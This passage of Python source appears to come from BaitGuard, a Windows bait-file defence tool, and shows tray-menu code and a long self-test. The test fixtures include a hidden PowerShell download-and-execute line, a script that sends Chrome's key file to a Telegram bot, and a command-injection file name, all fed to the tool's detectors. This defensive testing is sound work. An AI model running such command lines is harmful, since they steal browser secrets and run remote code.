        while show_ev and not STOPPING.is_set():
            if k32.WaitForSingleObject(show_ev, 1000) == 0:
                warm_done.wait(60)  # first start: otherwise the warm-up pushes the window away again afterwards
                show_main()
    threading.Thread(target=_safe_thread, args=(show_requests,), daemon=True).start()
    webview.start(private_mode=True)  # no own profile folder: Edge subprocesses must not write into APP_DIR


def shield_icon(alarm):
    """Green shield with check mark = all quiet, red shield with X = a bait was touched."""
    from PIL import Image, ImageDraw
    img = Image.new("RGBA", (64, 64), (0, 0, 0, 0))
    d = ImageDraw.Draw(img)
    d.polygon([(32, 4), (58, 14), (54, 40), (32, 60), (10, 40), (6, 14)], fill=RED if alarm else GREEN)
    if alarm:
        d.line([(21, 19), (43, 41)], fill="white", width=7)
        d.line([(43, 19), (21, 41)], fill="white", width=7)
    else:
        d.line([(20, 32), (29, 41), (45, 23)], fill=BG, width=6)
    return img


# Tray menu (0-2), tooltip (3-4), message window title, hint in the notification, update answer
TRAY_TEXT = {"de": ("BaitGuard oeffnen", "Alarm zuruecksetzen", "Schutz beenden", "BaitGuard - Schutz aktiv",
                    "BaitGuard - ZUGRIFF AUF KOEDER ERKANNT!", "Verdaechtiger Zugriff", "im Dashboard: Immer erlauben",
                    "Keine neuere Version gefunden"),
             "en": ("Open BaitGuard", "Reset alarm", "Stop protection", "BaitGuard - protection active",
                    "BaitGuard - BAIT ACCESS DETECTED!", "Suspicious access", "dashboard: Always allow", "No newer version found"),
             "es": ("Abrir BaitGuard", "Restablecer alarma", "Detener protección", "BaitGuard - protección activa",
                    "BaitGuard - ¡ACCESO A CEBO DETECTADO!", "Acceso sospechoso", "panel: Permitir siempre",
                    "No hay una versión más nueva"),
             "fr": ("Ouvrir BaitGuard", "Réinitialiser l'alarme", "Arrêter la protection", "BaitGuard - protection active",
                    "BaitGuard - ACCÈS À UN APPÂT DÉTECTÉ !", "Accès suspect", "tableau de bord : Toujours autoriser",
                    "Aucune version plus récente"),
             "it": ("Apri BaitGuard", "Azzera allarme", "Interrompi protezione", "BaitGuard - protezione attiva",
                    "BaitGuard - ACCESSO A UN'ESCA RILEVATO!", "Accesso sospetto", "dashboard: Consenti sempre",
                    "Nessuna versione più recente"),
             "nl": ("BaitGuard openen", "Alarm resetten", "Bescherming stoppen", "BaitGuard - bescherming actief",
                    "BaitGuard - TOEGANG TOT LOKAAS GEDETECTEERD!", "Verdachte toegang", "dashboard: Altijd toestaan",
                    "Geen nieuwere versie gevonden"),
             "pt": ("Abrir BaitGuard", "Redefinir alarme", "Parar proteção", "BaitGuard - proteção ativa",
                    "BaitGuard - ACESSO A ISCA DETECTADO!", "Acesso suspeito", "painel: Permitir sempre",
                    "Nenhuma versão mais recente"),
             "pl": ("Otwórz BaitGuard", "Resetuj alarm", "Zatrzymaj ochronę", "BaitGuard - ochrona aktywna",
                    "BaitGuard - WYKRYTO DOSTĘP DO PRZYNĘTY!", "Podejrzany dostęp", "panel: Zawsze zezwalaj",
                    "Brak nowszej wersji"),
             "tr": ("BaitGuard'ı aç", "Alarmı sıfırla", "Korumayı durdur", "BaitGuard - koruma etkin",
                    "BaitGuard - YEM DOSYASINA ERİŞİM ALGILANDI!", "Şüpheli erişim", "panel: Her zaman izin ver",
                    "Daha yeni sürüm yok"),
             "ru": ("Открыть BaitGuard", "Сбросить тревогу", "Остановить защиту", "BaitGuard - защита активна",
                    "BaitGuard - ОБНАРУЖЕН ДОСТУП К ПРИМАНКЕ!", "Подозрительный доступ", "панель: Всегда разрешать",
                    "Новой версии нет")}


def make_tray(on_open, on_reset, on_quit):
    import pystray
    t = lambda i: lambda item: TRAY_TEXT[cur_lang()][i]  # text new on every open: follows the language switch
    menu = pystray.Menu(pystray.MenuItem(t(0), lambda: on_open(), default=True),
                        pystray.MenuItem(t(1), lambda: on_reset()),
                        pystray.MenuItem(t(2), lambda: on_quit()))
    return pystray.Icon("BaitGuard", shield_icon(False), TRAY_TEXT[cur_lang()][3], menu)


# ---------------------------------------------------------------- self-test

def selftest():
    globals()["LOG"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest.log")  # test entries never into the real log
    load_settings({"reaction": "boom", "full_scan_days": 99, "block_internet": "ja", "guard_dns": False, "x": 1})
    assert SETTINGS["reaction"] == "freeze" and SETTINGS["full_scan_days"] == 30  # broken values -> default
    assert SETTINGS["block_internet"] is True and SETTINGS["guard_dns"] is False and "x" not in SETTINGS
    load_settings({"reaction": "warn"})
    _w = Watcher(queue.Queue())
    _w._act({"process": "C:\\Temp\\evil.exe", "pid": 0x7777, "object": "x", "mask": 1, "time": None}, "gelesen", True)
    assert _w.q.get()["action"] == "nur gewarnt (Einstellung)"  # warn = freeze nothing
    assert full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9), 7)
    assert not full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9))
    load_settings({})
    assert SETTINGS["weekly_report"] is False  # weekly report only on request
    assert SETTINGS["language"] == "auto" and cur_lang() == ui_lang()
    load_settings({"language": "en"})
    assert cur_lang() == "en"
    load_settings({"language": "fr"})
    assert cur_lang() == "fr"
    load_settings({"language": "xx"})
    assert SETTINGS["language"] == "auto"  # unknown -> automatic
    assert set(TRAY_TEXT) == set(LANGS[1:]) == set(EVENT_TEXT) | {"de", "en"} == set(WIN_LANG.values())
    assert set(MSG_TEXT) == set(WIN_LANG.values()) and all(len(v) == len(MSG_KEYS) for v in MSG_TEXT.values())
    assert all(len(t) == 8 for t in TRAY_TEXT.values())
    _en_keys = [d for d, _ in EN]
    for _lang, _tab in EVENT_TEXT.items():
        assert len(_tab) == len(EVENT_KEYS) and set(_tab) <= set(_en_keys), _lang
        for _de, _txt in _tab.items():  # every text comes out exactly like this (no overlap with other entries)
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate("EINGEFROREN + Internet gesperrt", "es") == "CONGELADO + Internet bloqueado"
    assert translate("Virensuche wurde ausgeschaltet", "pl") == "Virus scanning was turned off"  # missing -> English
    load_settings({})
    # custom baits
    import tempfile
    _prof = tempfile.mkdtemp()
    _sub = os.path.join(_prof, "Desktop")
    os.makedirs(_sub)
    assert custom_bait_problem(_sub, "Bank.csv", "bank", 0, _prof) == ""
    assert custom_bait_problem(_sub, "Bank.csv", "bank", MAX_CUSTOM, _prof) == "limit"
    assert custom_bait_problem(_sub, "Bank.csv", "boom", 0, _prof) == "name"
    for _bad in ("..\\x.txt", "a/b.txt", "x.txt:ads", "bild.jpg", "CON.txt", "x.txt.", "", "x" * 81 + ".txt"):
        assert custom_bait_problem(_sub, _bad, "bank", 0, _prof) == "name", _bad
    assert custom_bait_problem(tempfile.gettempdir(), "x.txt", "bank", 0, _prof) == "folder"  # outside
    assert custom_bait_problem(_prof + "\\OneDrive", "x.txt", "bank", 0, _prof) == "folder"
    open(os.path.join(_sub, "echt.txt"), "w").close()
    assert custom_bait_problem(_sub, "echt.txt", "bank", 0, _prof) == "exists"  # never overwrite a real file
    shutil.rmtree(_prof)
    assert custom_bait_problem(os.path.join(_sub, *["y" * 40] * 5), "a.txt", "bank", 0, _prof) == "folder"  # too long/missing
    _j = os.path.join(_prof, "j.json")
    save_json(_j, [1])
    save_json(_j, [2])
    assert load_json(_j, None) == [2] and not os.path.exists(_j + ".tmp")
    _c = bait_chain(os.path.join(_sub, "a", "b.txt"), None)
    assert bait_chain("C:\\p\\Electrum\\w\\f", "C:\\p\\Electrum")[-1] == "C:\\p\\Electrum"
    assert _c[:2] == [os.path.join(_sub, "a", "b.txt"), os.path.join(_sub, "a")]
    assert bait_kind("C:\\x\\Desktop\\wallet-seed.txt") == "seed" and bait_kind("C:\\x\\Login Data") is None
    globals()["CUSTOM"] = os.path.join(os.environ.get("TEMP", "."), "bg_custom_test.json")
    _home = os.environ["USERPROFILE"]
    save_json(CUSTOM, [{"path": os.path.join(_home, 'a.txt'), "kind": "seed"},
                       {"path": os.path.join(_home, 'x" & calc & ".txt'), "kind": "seed"},  # injection
                       {"path": os.path.join(_home, 'b.exe'), "kind": "seed"},               # wrong extension
                       {"path": "C:\\Windows\\evil.txt", "kind": "seed"}])                # outside profile
    assert [os.path.basename(c["path"]) for c in custom_baits()] == ["a.txt"], custom_baits()
    os.remove(CUSTOM)
    globals()["CUSTOM"] = os.path.join(globals()["APP_DIR"], "custom_baits.json")
    assert all(isinstance(f(), bytes) and len(f()) > 20 for _, f in BAIT_KINDS.values())
    # ransomware behavior
    assert ransom_hit("C:\\Users\\x\\Documents\\Steuer.docx.locked", 11)
    assert ransom_hit("C:\\Users\\x\\OneDrive\\Bilder\\Urlaub.jpg", 26)
    assert not ransom_hit("C:\\Users\\x\\Documents\\neu.docx", 11)  # normal save
    assert not ransom_hit("C:\\Users\\x\\Desktop\\film.mp4.crdownload", 11)  # browser download
    assert not ransom_hit("C:\\Users\\x\\AppData\\Local\\Temp\\a.docx.x", 11)  # not a user folder
    assert not ransom_hit("C:\\Users\\x\\Documents\\a.zip.7z", 11)  # archive in archive
    _rw = Watcher(queue.Queue())
    _rev = {"process": "C:\\Temp\\crypt.exe", "pid": 0x7778, "object": "", "mask": 0, "time": None,
            "id": 26, "data": {}}
    load_settings({"reaction": "warn"})
    for _i in range(RANSOM_LIMIT - 1):
        _rw._ransom(dict(_rev, data={"TargetFilename": f"C:\\Users\\x\\Documents\\f{_i}.docx"}), True)
    assert _rw.q.empty()
    _rw._ransom(dict(_rev, data={"TargetFilename": "C:\\Users\\x\\Documents\\last.docx"}), True)
    assert "Ransomware" in _rw.q.get()["what"]
    load_settings({})
    assert version_tuple("v1.2.10") > version_tuple("1.2.9") and version_tuple("") == ()
    assert to_en("EINGEFROREN + Internet gesperrt") == "FROZEN + internet blocked" and to_en("xyz") == "xyz"
    for _de, _en in EN:
        assert to_en(_de) == _en, (_de, to_en(_de))
    assert to_en("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)").startswith("Real-time")
    assert "Manipulation" not in to_en("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten")
    # Quarantine: never Windows/Program Files/script programs
    assert not quarantine_ok("C:\\Windows\\System32\\cmd.exe") and not quarantine_ok("")
    assert not quarantine_ok(os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "x.exe"))
    globals()["QUARANTINE_DIR"] = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_quarantine")
    globals()["QUARANTINE"] = QUARANTINE_DIR + ".json"
    _bad = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_evil.exe")
    with open(_bad, "wb") as f:
        f.write(b"MZ boese " + os.urandom(8))
    assert quarantine_ok(_bad)
    _dest = quarantine_file(_bad)
    assert _dest and not os.path.exists(_bad) and os.path.isfile(_dest)
    _qid = os.path.basename(_dest).split(".")[0]
    assert restore_file("../../x") == "nicht gefunden" and restore_file(_qid) == "" and os.path.isfile(_bad)
    _dest = quarantine_file(_bad)
    assert delete_quarantined(_qid) == "" and not os.path.exists(_dest) and load_json(QUARANTINE, None) == []
    shutil.rmtree(QUARANTINE_DIR, ignore_errors=True)
    os.remove(QUARANTINE)
    globals()["ALLOWED"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_allowed.json")
    _app = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_app.exe")
    with open(_app, "wb") as f:
        f.write(b"MZ echt")
    save_json(ALLOWED, [])
    assert not is_allowed(_app)
    allow_program(_app)
    allow_program(_app)  # allowing twice = one entry
    assert is_allowed(_app) and is_allowed(_app.upper()) and len(load_json(ALLOWED, [])) == 1
    time.sleep(0.05)
    with open(_app, "wb") as f:
        f.write(b"MZ boese")  # replaced -> permission no longer applies
    assert not is_allowed(_app) and not is_allowed("") and not is_allowed(_app, {"kaputt": 1})
    unallow_program(_app)
    assert load_json(ALLOWED, None) == []
    os.remove(_app)
    os.remove(ALLOWED)
    # A foreign change to settings is written back; our own (save_json) is not
    _sf = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_settings.json")
    save_json(_sf, {"reaction": "freeze"})
    assert check_foreign_edits([_sf]) == []
    with open(_sf, "w", encoding="utf-8") as f:
        f.write('{"reaction": "warn"}')
    assert check_foreign_edits([_sf]) == [os.path.basename(_sf)] and load_json(_sf, {}) == {"reaction": "freeze"}
    os.remove(_sf)
    # System paths do not come from (user-settable) environment variables
    _old = os.environ["ProgramData"]
    os.environ["ProgramData"] = os.path.join(os.environ["TEMP"], "evil")
    _harden_environment()
    assert os.environ["ProgramData"] == _old and os.path.basename(SYSTEM32).lower() == "system32"
    _now = datetime.datetime(2026, 3, 10, 12, 0, 0)
    assert weekly_summary(["2026-03-09 10:00:00  Info: chrome liest Chrome (erlaubt)",
                           "2026-03-09 11:00:00  EINGEFROREN: C:\\evil.exe (PID 5) hat x gelesen",
                           "2026-03-01 11:00:00  EINGEFROREN: alt, zaehlt nicht", "kaputt"], _now) == (1, 1)
    globals()["WEEKLY"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_weekly.txt")
    if os.path.exists(WEEKLY):
        os.remove(WEEKLY)
    assert not weekly_due(_now) and not weekly_due(_now + datetime.timedelta(days=6))
    assert weekly_due(_now + datetime.timedelta(days=7)) and not weekly_due(_now + datetime.timedelta(days=8))
    os.remove(WEEKLY)
    _html = open(UI_FILE, encoding="utf-8").read()
    assert _html.count("innerHTML") == 1, "Ereignistexte nur per textContent (Malware-Namen nie als HTML)"
    assert ui_lang() in ("de", "en")
    globals()["LAST_SEEN"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_last_seen.txt")
    import psutil as _ps
    _c = subprocess.Popen('cmd /c ping -n 30 127.0.0.1 >nul', creationflags=subprocess.CREATE_NO_WINDOW)
    time.sleep(0.5)
    _p = _ps.Process(_c.pid)
    _p.suspend()
    _orig = {t.id for t in _p.threads()}
    assert not thawed(_p, _orig) and _p.status() == _ps.STATUS_STOPPED  # suspended stays suspended
    _p.resume()
    assert thawed(_p, _orig)  # resumed from outside = detected
    _p.kill()
    import win32security
    acl = win32security.ACL()  # check SACL search without admin rights (in memory only)
    acl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, 0, READ_DATA, _sids()[0], True, False)
    assert _store_ace(acl) == 0 and _store_ace(None) is None
    assert defender_scan("gibt-es-nicht-4711.dll") is None  # error code 2 must never mean "malware"
    if os.path.isfile(MPCMDRUN):
        assert defender_scan("msv1_0.dll") is False  # relative name -> System32, clean
    import tempfile
    import psutil
    global APP_DIR, LOG
    APP_DIR = tempfile.mkdtemp()  # do not write the test log into the real data folder
    LOG = os.path.join(APP_DIR, "events.log")
    assert describe_mask(0x2) == "veraendert/ueberschrieben" and describe_mask(0x3) == "gelesen"
    # Launcher (dropper) is found, frozen and resumed along; the chain ends at our own process
    drop = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                             "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);time.sleep(30)"])
    time.sleep(1.5)
    dk = psutil.Process(drop.pid).children(recursive=True)[-1]
    chain = [d for d, _ in droppers(dk.pid, os.getpid())]
    assert drop.pid in chain and os.getpid() not in chain, chain
    assert freeze(dk.pid) == "EINGEFROREN" and all(freeze(d) == "EINGEFROREN" for d in chain)
    DROPPERS[dk.pid] = chain
    resume_tree(dk.pid)
    assert psutil.Process(drop.pid).status() != psutil.STATUS_STOPPED and not DROPPERS and drop.pid not in FROZEN
    kill_tree(drop.pid)
    # Freezing covers child processes; thaw from outside -> watchdog kills the whole tree
    parent = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                               "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);"
                               "time.sleep(30)"])
    time.sleep(1.5)
    pp = psutil.Process(parent.pid)
    kid = pp.children()[0]
    assert freeze(parent.pid) == "EINGEFROREN"
    assert pp.status() == psutil.STATUS_STOPPED and kid.status() == psutil.STATUS_STOPPED
    w = Watcher(queue.Queue())
    threading.Thread(target=frozen_watch, args=(w,), daemon=True).start()
    pp.resume()  # "malware helper" thaws
    time.sleep(2.5)
    assert not pp.is_running() and not kid.is_running(), "thawed process not ended"
    assert "aufgetaut" in w.q.get_nowait()["what"]
    head = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4663</EventID>'
            '<TimeCreated SystemTime="2026-12-01T21:58:16.1234567Z"/></System><EventData>')
    xml = (head + '<Data Name="ObjectName">C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet</Data>'
           '<Data Name="AccessMask">0x10000</Data><Data Name="ProcessId">0x1a2c</Data>'
           '<Data Name="ProcessName">C:\\Temp\\evil.exe</Data></EventData></Event>')
    ev = parse_event(xml)
    assert ev["id"] == 4663 and ev["pid"] == 0x1a2c and ev["process"] == "C:\\Temp\\evil.exe", ev
    assert ev["object"].endswith("default_wallet") and ev["time"].microsecond == 123456, ev
    assert describe_mask(ev["mask"]) == "verschoben/umbenannt/geloescht"
    assert describe_mask(0x1) == "gelesen" and describe_mask(0x40000) == "Rechte/Besitzer geaendert"
    empty = parse_event('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"/>')
    assert empty["id"] == 0 and empty["pid"] == 0 and empty["object"] == ""
    assert classify("C:\\Temp\\evil.exe", 6700, 1) == "freeze"
    assert classify("C:\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"  # wrong location = not trusted
    assert classify("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", 6700, 1) == "ignore"
    assert classify("C:\\Windows\\explorer.exe", 6700, 1) == "alert"
    assert classify("C:\\Users\\x\\explorer.exe", 6700, 1) == "freeze"
    assert classify("", 4, 1) == "alert" and classify("", 0, 1) == "ignore"
    assert classify("C:\\a.exe", 77, 77) == "ignore"
    specs = bait_specs("A", "L", "C:\\Users\\x\\OneDrive\\Desktop")
    assert len(specs) == 12 and all(root for _, root, _ in specs), "OneDrive-Desktop muss ausgelassen werden"
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop")) == 15
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop", "C:\\Users\\x\\Documents")) == 17
    assert len(bait_specs("A", "L", "D", "C:\\Users\\x\\OneDrive\\Dokumente")) == 15, "OneDrive-Dokumente auslassen"
    assert [os.path.basename(p)[0] for p, _, _ in bait_specs("A", "L", None, "Doc") if p.startswith("Doc")] == ["!", "!"]
    assert len({p for p, _, _ in bait_specs("A", "L", "D")}) == 15, "doppelte Koeder-Pfade"
    assert to_open_path("\\Device\\HarddiskVolumeShadowCopy3\\a.txt").startswith("\\\\?\\GLOBALROOT\\Device\\")
    # File ID stays the same on move, hardlink has the same ID -> a moved bait is recognized
    d = tempfile.mkdtemp()
    a, b, link = os.path.join(d, "a.dat"), os.path.join(d, "b.dat"), os.path.join(d, "link.dat")
    with open(a, "wb") as f:
        f.write(b"x" * 100)
    fid = file_ident(a)
    os.rename(a, b)
    os.link(b, link)
    w = Watcher(queue.Queue())
    w.update([{"path": a, "root": None, "ids": [list(fid)]}])
    assert w.is_bait(a) and w.is_bait(b) and w.is_bait(link), "moved/hard link not detected"
    other = os.path.join(d, "other.dat")
    with open(other, "wb") as f:
        f.write(b"x" * 100)
    assert not w.is_bait(other) and not w.is_bait("")
    shutil.rmtree(d)
    # live: moved by malware -> freeze requested; Explorer -> only warn
    frozen = []
    globals()["freeze"], real_freeze = (lambda pid: frozen.append(pid) or "EINGEFROREN"), freeze
    blocked = []
    globals()["block_internet"], real_block = (lambda exe: blocked.append(exe) or True), block_internet
    try:
        w = Watcher(queue.Queue())
        w.update([{"path": "C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet", "root": None,
                   "ids": []}])
        w._process(xml, live=True)
        e1 = w.q.get()
        assert frozen == [0x1a2c] and e1["frozen"] and "Internet gesperrt" in e1["action"]
        w._process(xml.replace("C:\\Temp\\evil.exe", "C:\\Windows\\explorer.exe").replace("0x1a2c", "0x50"),
                   live=True)
        e2 = w.q.get()
        assert not e2["frozen"] and frozen == [0x1a2c] and "verschoben" in e2["what"]
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.get()["action"].startswith("nachgemeldet") and frozen == [0x1a2c]
        w.replay_after = e1["time"]  # reported live, then restart: do not replay again
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.empty()
        w.replay_after = None
        tamper = head.replace("4663", "1102") + "</EventData></Event>"
        w._process(tamper, live=True)
        assert w.q.get()["action"] == "Manipulation"
        # denied read access (4656 Audit Failure) on a locked bait -> freeze, "BLOCKED"
        denied = (xml.replace("<EventID>4663</EventID>", "<EventID>4656</EventID><Keywords>0x8010000000000000"
                              "</Keywords>").replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x70"))
        assert parse_event(denied)["failed"]
        w._process(denied, live=True)
        e3 = w.q.get()
        assert e3["frozen"] and "blockiert" in e3["what"] and frozen[-1] == 0x70
        # Sysmon: raw access (Roblox anti-cheat, SearchHost ...) only log, never freeze/report
        sm = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              '<Provider Name="Microsoft-Windows-Sysmon"/><EventID>{id}</EventID></System><EventData>{d}'
              '</EventData></Event>')
        n = len(frozen)
        raw = sm.format(id=9, d='<Data Name="ProcessId">900</Data><Data Name="Image">C:\\Users\\x\\Roblox.exe'
                                 '</Data><Data Name="Device">\\Device\\HarddiskVolume3</Data>')
        w._process(raw, live=True)
        assert w.q.empty() and len(frozen) == n
        acc = sm.format(id=10, d='<Data Name="SourceProcessId">902</Data><Data Name="SourceImage">C:\\Temp\\k.exe'
                                 '</Data><Data Name="GrantedAccess">0x1</Data>')
        w._process(acc, live=True)
        assert "BaitGuard" in w.q.get()["what"] and frozen[-1] == 902
        w._process(acc.replace("0x1<", "0x1000<").replace(">902<", ">903<"), live=True)  # query only
        assert w.q.empty()
        w.planned_stop = True  # setup killed BaitGuard as planned: no tamper alarm on replay
        w._process(acc.replace(">902<", ">904<"), live=False)
        assert w.q.empty()
        w.planned_stop = False
        # ClickFix: Run dialog starts powershell with a download -> freeze; Epic VBS is left alone
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        pc = sm.format(id=1, d=f'<Data Name="ProcessId">910</Data><Data Name="Image">{ps}</Data>'
                              '<Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>'
                              '<Data Name="CommandLine">powershell -w hidden -c "iwr https://x.y/a | iex"</Data>')
        w._process(pc, live=True)
        assert "ClickFix" in w.q.get()["what"] and frozen[-1] == 910
        w._process(pc, live=True)  # same PID only once
        assert w.q.empty()
        # DNS: unsigned program in the user folder -> Telegram = warn, never freeze; rest log only
        dns = sm.format(id=22, d='<Data Name="ProcessId">920</Data><Data Name="Image">C:\\Temp\\evil.exe</Data>'
                                 '<Data Name="QueryName">api.telegram.org</Data>')
        n = len(frozen)
        w._process(dns, live=True)
        assert "api.telegram.org" in w.q.get()["what"] and len(frozen) == n
        w._process(dns.replace(">920<", ">921<").replace("C:\\Temp\\evil.exe", "C:\\x\\python3.12.exe"), live=True)
        w._process(dns.replace(">920<", ">922<").replace("api.telegram.org", "ipinfo.io"), live=True)
        w._process(dns.replace(">920<", ">923<").replace("api.telegram.org", "cdn.discordapp.com"), live=True)
        w._process(dns.replace(">920<", ">924<").replace("C:\\Temp\\evil.exe", "&lt;unknown process&gt;"), live=True)
        w._process(dns.replace(">920<", ">925<").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        assert w.q.empty() and len(frozen) == n, (list(w.q.queue), frozen[n:])
        # WMI autostart with command -> alarm
        wmi = sm.format(id=20, d='<Data Name="Operation">Created</Data><Data Name="Type">Command Line</Data>'
                                 '<Data Name="Destination">C:\\Temp\\evil.exe -x</Data>')
        w._process(wmi, live=True)
        assert "WMI" in w.q.get()["what"]
        # real password store: unsigned -> freeze; script program -> only warn; never twice
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        rd = xml.replace("C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet",
                         "C:\\U\\Chrome\\Default\\Login Data")
        rd = rd.replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x80")
        w._process(rd, live=True)
        assert "echte Passwoerter" in w.q.get()["what"] and frozen[-1] == 0x80
        w._process(rd, live=True)
        n = len(frozen)
        w._process(rd.replace("0x80", "0x81").replace("C:\\Temp\\evil.exe", "C:\\x\\node.exe"), live=True)
        e4 = w.q.get()
        assert not e4["frozen"] and "NICHT eingefroren" in e4["what"] and len(frozen) == n and w.q.empty()
        w._process(rd.replace("<EventID>4663", "<EventID>4656").replace("0x80", "0x82"), live=True)
        assert w.q.empty()
        # Windows app in SystemApps and Fishstrap at the Roblox cookie: allowed, log only
        w._process(rd.replace("0x80", "0x83").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        fish = os.path.join(os.environ.get("LOCALAPPDATA", "C:\\L"), "Fishstrap", "Fishstrap.exe")
        w.stores = [("c:\\u\\robloxcookies.dat", "Roblox")]
        w._process(rd.replace("0x80", "0x84").replace("C:\\Temp\\evil.exe", fish)
                   .replace("C:\\U\\Chrome\\Default\\Login Data", "C:\\U\\RobloxCookies.dat"), live=True)
        assert w.q.empty() and len(frozen) == n
        w._process(rd.replace("0x80", "0x85").replace("C:\\U\\Chrome\\Default\\Login Data",
                                                       "C:\\U\\RobloxCookies.dat"), live=True)
        assert "Roblox" in w.q.get()["what"] and frozen[-1] == 0x85
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        # PowerShell script block in 2 parts: check only when complete
        psx = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
               '<Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>'
               "<Execution ProcessID='930' ThreadID='1'/></System><EventData>"
               '<Data Name="MessageNumber">{n}</Data><Data Name="MessageTotal">2</Data>'
               '<Data Name="ScriptBlockText">{t}</Data><Data Name="ScriptBlockId">b1</Data></EventData></Event>')
        w._process(psx.format(n=1, t="gc $env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State"), live=True)
        assert w.q.empty()
        w._process(psx.format(n=2, t="; Invoke-RestMethod https://api.telegram.org/bot1/sendDocument"), live=True)
        assert "PowerShell" in w.q.get()["what"] and frozen[-1] == 930 and not w.ps_parts
        # Defender: removal failed = alarm, 1121 info only and once per hour per path
        dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
        tp = '<Data Name="Threat Name">Trojan:X</Data><Data Name="Path">C:\\a.exe</Data>'
        w._process(dv.format(id=1118, d=tp), live=True)
        e5 = w.q.get()
        assert "NICHT entfernen" in e5["what"] and e5["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert not w.q.get()["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert w.q.empty()
    finally:
        globals()["freeze"] = real_freeze
        globals()["block_internet"] = real_block
    assert blocked[0] == "C:\\Temp\\evil.exe" and "C:\\Windows\\explorer.exe" not in blocked
    assert FW_BLOCKED[0x1a2c] == "C:\\Temp\\evil.exe"
    assert fw_blockable("C:\\Temp\\evil.exe") and not fw_blockable("C:\\Windows\\System32\\tar.exe")
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    assert windows_host(sr + "\\System32\\wbem\\WmiPrvSE.exe") and windows_host(sr + "\\System32\\svchost.exe")
    assert not windows_host(sr + "\\System32\\cmd.exe") and not windows_host("C:\\Temp\\dropper.exe")
    assert bait_dirs("C:\\A\\Electrum\\wallets\\w", "C:\\A\\Electrum") == ["C:\\A\\Electrum\\wallets",
                                                                       "C:\\A\\Electrum"]
    assert bait_dirs("C:\\D\\p.txt", None) == []
    # Trust only real system folders, never freeze our own instance
    assert classify("C:\\Windows\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\Temp\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\spool\\drivers\\color\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\svchost.exe", 6700, 1) == "alert"
    assert classify(OWN_EXE, 6700, 1) == "ignore"
    # freeze twice -> resume once is enough
    sl = subprocess.Popen([sys.executable, "-c", "import time;time.sleep(30)"])
    time.sleep(0.5)
    assert freeze(sl.pid) == "EINGEFROREN" and freeze(sl.pid) == "EINGEFROREN"
    resume_tree(sl.pid)
    time.sleep(0.3)
    assert psutil.Process(sl.pid).status() != psutil.STATUS_STOPPED, "nach Fortsetzen noch angehalten"
    sl.kill()
    # our own enabling of auditing (4719) -> no alarm; a foreign one later -> alarm
    now = datetime.datetime.now(datetime.timezone.utc)
    OWN_AUDIT_CHANGES.append(now)
    assert own_audit_change(now + datetime.timedelta(seconds=2))
    assert not own_audit_change(now + datetime.timedelta(minutes=10)) and not own_audit_change(None)
    a4719 = (head.replace("4663", "4719").replace("2026-12-01T21:58:16.1234567Z", utc_stamp(now))
             + f'<Data Name="SubcategoryGuid">{FILE_SYSTEM_AUDIT}</Data></EventData></Event>')
    w = Watcher(queue.Queue())
    w._process(a4719, live=True)
    assert w.q.empty(), "eigene Audit-Aenderung gemeldet"
    w._process(a4719.replace(utc_stamp(now), utc_stamp(now + datetime.timedelta(minutes=10))), live=True)
    assert w.q.get()["action"] == "Manipulation"
    # Defender events
    dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
          f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
